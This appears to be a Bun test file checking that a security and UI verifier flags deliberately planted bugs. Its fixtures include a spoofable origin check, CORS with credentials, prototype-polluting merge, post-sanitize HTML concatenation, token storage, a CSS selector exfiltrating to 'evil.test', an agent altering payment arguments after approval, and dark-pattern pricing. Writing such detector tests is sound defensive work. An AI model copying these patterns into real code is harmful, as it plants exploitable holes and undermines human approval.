// Planted-bug regression corpus (P19-P32).
import { describe, expect, test } from "bun:test"
import { computeCanonicalArgsDigest, verifyAgentTrace } from "../src/check/agent"
import { checkDarkPatterns } from "../src/check/compliance"
import { verifyCssExfilSurface } from "../src/check/css-exfil"
import { verifyHeaderPolicies } from "../src/check/headers"
import { verifyEditLens } from "../src/check/lenses"
import { checkOriginGuard } from "../src/check/postmessage"
import { applyTransducer, verifySanitizer } from "../src/check/sanitizer"
import { verifySignalGraph } from "../src/check/signals"
import { verifyMonotonicPrefixFrames, verifyPartialSchemaSafety, verifySseAbortFsm } from "../src/check/stream"
import { verifyAgentUiSource } from "../src/verify/agent-ui/index"
import { verifyCrossOrigin } from "../src/verify/cross-origin/index"
import { verifyStorageLensMigration } from "../src/verify/lens/index"
import { verifyOcapConfinement } from "../src/verify/ocap/index"
import { verifyProtoClobber } from "../src/verify/proto-clobber/index"
import { verifyRenderCostBudget, verifyRenderCostSource } from "../src/verify/render-cost/index"
import { verifySanitizerDominance } from "../src/verify/sanitizer/index"
import { verifySignalSource } from "../src/verify/signals/index"
import { verifyTaintHygiene } from "../src/verify/taint/index"

describe("Planted-bug regression corpus (P19-P32)", () => {
  test("P19 & P20: PII leak and dark pattern + drip pricing", async () => {
    const pii = await verifyTaintHygiene([
      {
        path: "leak.ts",
        code: `
          export const leak = (userEmail: string, authToken: string) => {
            console.log(userEmail)
            localStorage.setItem("tok", authToken)
          }
        `,
      },
    ])
    expect(pii.ok).toBe(false)
    expect(pii.findings.some((f) => f.sink === "console")).toBe(true)
    expect(pii.findings.some((f) => f.sink === "storage")).toBe(true)

    const dark = checkDarkPatterns({
      consentFsm: {
        name: "banner",
        initial: "open",
        positiveGoal: "accepted",
        negativeGoal: "rejected",
        positiveLabel: "Accept",
        negativeLabel: "Reject",
        transitions: [
          { from: "open", to: "accepted", action: "accept" },
          { from: "open", to: "prefs", action: "prefs" },
          { from: "prefs", to: "rejected", action: "reject" },
        ],
      },
      toggles: [{ id: "ads", category: "marketing", initialChecked: true }],
      pricing: {
        name: "checkout",
        displayedTotalCents: 4900,
        chargeTotalCents: 6400,
        lineItems: [
          { label: "Ticket", amountCents: 4900, disclosedUpfront: true },
          { label: "Fee", amountCents: 1500, disclosedUpfront: false },
        ],
      },
    })
    expect(dark.ok).toBe(false)
    expect(dark.diagnostics.some((d) => d.ruleId === "screenproof/compliance-fsm-asymmetry")).toBe(true)
    expect(dark.diagnostics.some((d) => d.ruleId === "screenproof/compliance-drip-pricing")).toBe(true)
  })

  test("P21, P22, P23, P24, P25 & P26: web security corpus", async () => {
    const origin = checkOriginGuard({ kind: "includes", substring: "app.example" }, ["https://app.example"])
    expect(origin.ok).toBe(false)
    expect(origin.witness).toBe("https://app.example.attacker.test")

    const bridge = await verifyCrossOrigin(
      [
        {
          path: "bridge.ts",
          code: `window.addEventListener("message", (event) => { if (event.origin.includes("app.example")) window.parent.postMessage("ok", "*") })`,
        },
      ],
      { allowedOrigins: ["https://app.example"] }
    )
    expect(bridge.ok).toBe(false)
    expect(bridge.findings.some((f) => f.code === "origin-guard-spoofable")).toBe(true)

    const headers = verifyHeaderPolicies([
      {
        route: "/api/me",
        sensitive: true,
        contentType: "json",
        headers: { "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Credentials": "true", "Set-Cookie": "sid=1; SameSite=None" },
        setsCookie: true,
      },
    ])
    expect(headers.ok).toBe(false)
    expect(headers.findings.some((f) => f.code === "cors-wildcard-credentials")).toBe(true)

    const proto = await verifyProtoClobber([
      { path: "merge.ts", code: `export const merge = (t: Record<string, unknown>, s: Record<string, unknown>) => { for (const k of Object.keys(s)) { t[k] = s[k] } }` },
    ])
    expect(proto.ok).toBe(false)
    expect(proto.findings.some((f) => f.code === "unguarded-proto-write")).toBe(true)

    const escaper = {
      name: "escapeHtml",
      kind: "escaper" as const,
      rules: [
        { from: "&", to: "&amp;" },
        { from: "<", to: "&lt;" },
        { from: ">", to: "&gt;" },
        { from: '"', to: "&quot;" },
        { from: "'", to: "&#39;" },
      ],
      forbiddenOutputChars: ["<", ">", '"', "'"],
    }
    expect(applyTransducer(escaper, "&amp;")).toBe("&amp;amp;")
    expect(verifySanitizer(escaper).ok).toBe(true)

    const concat = await verifySanitizerDominance(
      [
        {
          path: "view.tsx",
          code: `export const View = ({ x, extra }: { x: string; extra: string }) => <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(x) + extra }} />`,
        },
      ],
      { cspHeaders: ["trusted-types safe-only"] }
    )
    expect(concat.ok).toBe(false)
    expect(concat.findings.some((f) => f.code === "post-sanitize-concat")).toBe(true)

    const ocap = await verifyOcapConfinement([{ path: "entry.ts", code: `export const run = () => globalThis["fetch"]("/secret")` }], "entry.ts", { allowed: [] })
    expect(ocap.ok).toBe(false)
    expect(ocap.findings.some((f) => f.authority === 'globalThis["fetch"]')).toBe(true)

    const css = verifyCssExfilSurface(`input[value^="s"] { background: url("https://evil.test/s"); }`, {
      hasUntrustedCss: true,
      exposedDomAttributes: ["data-token"],
    })
    expect(css.ok).toBe(false)
    expect(css.findings.some((f) => f.code === "sensitive-attribute-selector")).toBe(true)
  })

  test("P27, P29, P30, P31 & P32: agent HITL, signals, streaming, lens, and render cost", async () => {
    const approved = computeCanonicalArgsDigest({ amount: 50 })
    const tampered = computeCanonicalArgsDigest({ amount: 50000 })
    const trace = verifyAgentTrace({
      initialPrivilege: "read-only",
      artifacts: [],
      flows: [],
      events: [
        { kind: "hitl-approve", step: 1, actionId: "pay", canonicalArgsDigest: approved, singleUseNonce: "n-1" },
        { kind: "action-exec", step: 2, actionId: "pay", canonicalArgsDigest: tampered, singleUseNonce: "n-1", privileged: true },
      ],
    })
    expect(trace.ok).toBe(false)
    expect(trace.findings.some((f) => f.code === "hitl-arg-digest-mismatch")).toBe(true)

    const agentSrc = await verifyAgentUiSource(
      [
        {
          path: "agent.ts",
          code: `export const handle = () => { const args = { amount: 10 }; requestApproval("pay", args, "n"); args.amount = 9999; executeTool("pay", args, "n") }`,
        },
      ],
      { initialPrivilege: "read-only" }
    )
    expect(agentSrc.ok).toBe(false)
    expect(agentSrc.findings.some((f) => f.code === "hitl-arg-digest-mismatch")).toBe(true)

    const sigGraph = await verifySignalGraph({
      scheduler: "push-naive",
      nodes: [
        { id: "x", kind: "source", initialValue: 1 },
        { id: "a", kind: "computed", deps: ["x"], compute: async (v) => Number(v.x) * 2 },
        { id: "b", kind: "computed", deps: ["x"], compute: async (v) => Number(v.x) + 1 },
        { id: "sum", kind: "computed", deps: ["a", "b"], compute: async (v) => Number(v.a) + Number(v.b) },
      ],
      updates: [{ name: "setX", batched: true, writes: [{ signalId: "x", value: 2 }] }],
    })
    expect(sigGraph.ok).toBe(false)
    expect(sigGraph.findings.some((f) => f.code === "diamond-glitch-witness")).toBe(true)

    const sigSrc = await verifySignalSource(
      `const [a, setA] = createSignal(1); const b = createMemo(() => a() * 2); const c = createMemo(() => a() + 1); const s = createMemo(() => b() + c()); setA(2)`,
      { scheduler: "push-naive" }
    )
    expect(sigSrc.report.ok).toBe(false)

    const partial = verifyPartialSchemaSafety({ kind: "object", fields: { user: { kind: "object", fields: { name: { kind: "string" } } } } }, [
      { path: "user.name", operation: "call-method" },
    ])
    expect(partial.ok).toBe(false)
    expect(verifySseAbortFsm({ initial: "idle", maxReconnectAttempts: 99, transitions: [{ from: "aborted", to: "streaming", event: "chunk", checksEpoch: false }] }).ok).toBe(false)
    expect(
      verifyMonotonicPrefixFrames([
        { text: "Hello world", keys: ["a", "b"] },
        { text: "Hello there", keys: ["b", "a"] },
      ]).ok
    ).toBe(false)

    const badLens = verifyEditLens(
      {
        name: "lossy",
        get: (s: { theme: string }) => s.theme.toUpperCase(),
        put: (_s: { theme: string }, theme: string) => ({ theme: theme.trim() }),
      },
      [{ theme: "light" }],
      ["dark"]
    )
    expect(badLens.ok).toBe(false)
    expect(badLens.findings.some((f) => f.code === "get-put-violation")).toBe(true)

    const badMigration = await verifyStorageLensMigration({
      name: "broken_v1_v2",
      storageKind: "localStorage",
      source: `export type V1 = { n: number }; export type V2 = { m: number }; export const up = (s: V1): V2 => ({ m: s.n + 1 }); export const down = (v: V2): V1 => ({ n: v.m })`,
    })
    expect(badMigration.ok).toBe(false)

    const costBudget = await verifyRenderCostBudget({
      name: "unvirt_list",
      virtualized: false,
      minItemHeight: 40,
      maxViewportHeight: 800,
      maxListLength: 10_000,
      perItemNodes: 4,
      headerNodes: 6,
      maxDomNodes: 500,
    })
    expect(costBudget.ok).toBe(false)
    expect(costBudget.findings.some((f) => f.code === "dom-cardinality-exceeds-budget")).toBe(true)

    const costSrc = await verifyRenderCostSource(`
      import {createContext} from "react"
      const ThemeContext = createContext({mode:"light"})
      export function Grid({ rows }: { rows: { cells: string[] }[] }) {
        return <ThemeContext.Provider value={{ mode: "dark" }}>{rows.map((r) => <div>{r.cells.map((c) => <span>{c}</span>)}</div>)}</ThemeContext.Provider>
      }
    `)
    expect(costSrc.ok).toBe(false)
    expect(costSrc.findings.some((f) => f.code === "nested-unvirtualized-map")).toBe(true)
  }, 30_000)
})
